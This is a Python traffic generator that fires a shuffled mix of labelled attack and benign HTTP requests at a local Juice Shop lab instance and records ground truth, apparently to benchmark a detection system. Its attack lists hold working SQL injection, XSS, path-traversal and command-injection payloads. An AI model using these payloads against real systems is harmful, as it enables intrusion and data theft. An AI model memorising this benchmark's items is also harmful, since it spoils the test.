#!/usr/bin/env python3
import sys, os, csv, json, time, random, datetime
import urllib.request, urllib.error, urllib.parse

BASE = "http://juice-shop:3000"
run = sys.argv[1] if len(sys.argv) > 1 else "test"
out_dir = sys.argv[2] if len(sys.argv) > 2 else "/results"

def search(q):
    return ("GET", "/rest/products/search?q=" + urllib.parse.quote(q, safe=""), None)
def login(email, pw="x"):
    return ("POST", "/rest/user/login", {"email": email, "password": pw})
def get(path):
    return ("GET", path, None)

ATTACKS = []
ATTACKS += [("sqli_body", login(e)) for e in [
    "' OR 1=1--", "admin' OR 1=1--", "' OR '1'='1", "' OR 'a'='a",
    "' or 1 = 1 --", "admin'--", "') OR ('1'='1", "' OR 2>1--"]]
ATTACKS += [("sqli_uri", search(q)) for q in [
    "x')) UNION SELECT * FROM Users--",
    "x')) UNION SELECT id,email,password,4,5,6,7,8,9 FROM Users--",
    "' OR 1=1--", "x')) AND 1=1--", "x')) ORDER BY 10--",
    "x'); SELECT sqlite_version();--",
    "x')) AND (SELECT COUNT(*) FROM sqlite_master)>0--",
    "x')) UN/**/ION SEL/**/ECT 1,2,3--"]]
ATTACKS += [("xss", search(q)) for q in [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>", '<iframe src="javascript:alert(1)">',
    '"><script>alert(document.cookie)</script>', "<body onload=alert(1)>",
    '<a href="javascript:alert(1)">x</a>', "<ScRiPt>alert(1)</ScRiPt>"]]
ATTACKS += [("traversal", get(p)) for p in [
    "/ftp/../../../../etc/passwd", "/ftp/..%2f..%2f..%2fetc%2fpasswd",
    "/assets/../../../etc/passwd", "/ftp/eastere.gg%2500.md",
    "/..%5c..%5c..%5cwindows%5cwin.ini"]]
ATTACKS += [("cmdi", search(q)) for q in [
    "x;cat /etc/passwd", "x|whoami", "$(id)", "`id`"]]

BENIGN = []
BENIGN += [("benign_search", search(q)) for q in [
    "apple", "banana", "lemon", "orange juice", "melon",
    "fruit punch", "green smoothie", "carrot", "berry mix", "ginger"]]
BENIGN += [("benign_edge", search(q)) for q in [
    "O'Brien", "juice & vegetables", "i <3 juice", "javascript course",
    "select your favorite", "union jack", "1=1 is true"]]
BENIGN += [("benign_page", get(p)) for p in [
    "/", "/api/Products", "/api/Quantitys", "/rest/admin/application-version",
    "/rest/products/1/reviews", "/rest/products/2/reviews",
    "/assets/public/favicon_js.ico", "/ftp", "/rest/user/whoami",
    "/rest/products/search?q="]]
BENIGN += [("benign_login", login(e, p)) for e, p in [
    ("alice@example.com", "Passw0rd!"), ("bob@example.com", "hunter2"),
    ("carol@example.com", "correct horse")]]

def send(tid, method, path, body):
    sep = "&" if "?" in path else "?"
    url = f"{BASE}{path}{sep}tid={tid}"
    data = None
    headers = {"User-Agent": "cti-bench/1.0"}
    if body is not None:
        data = json.dumps(body).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, method=method, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception as e:
        return "ERR:" + type(e).__name__

items = []
for i, (cat, req) in enumerate(ATTACKS, 1):
    items.append((f"{run}-att-{i:03d}", "attack", cat, req))
for i, (cat, req) in enumerate(BENIGN, 1):
    items.append((f"{run}-ben-{i:03d}", "benign", cat, req))
random.Random(42).shuffle(items)

os.makedirs(out_dir, exist_ok=True)
with open(os.path.join(out_dir, f"{run}_truth.csv"), "w", newline="") as f:
    w = csv.writer(f)
    w.writerow(["tid", "label", "category", "method", "path", "status", "sent_at"])
    for tid, label, cat, (method, path, body) in items:
        sent = datetime.datetime.now(datetime.timezone.utc).isoformat()
        status = send(tid, method, path, body)
        w.writerow([tid, label, cat, method, path, status, sent])
        time.sleep(0.1)
print(len(items), "requests sent")
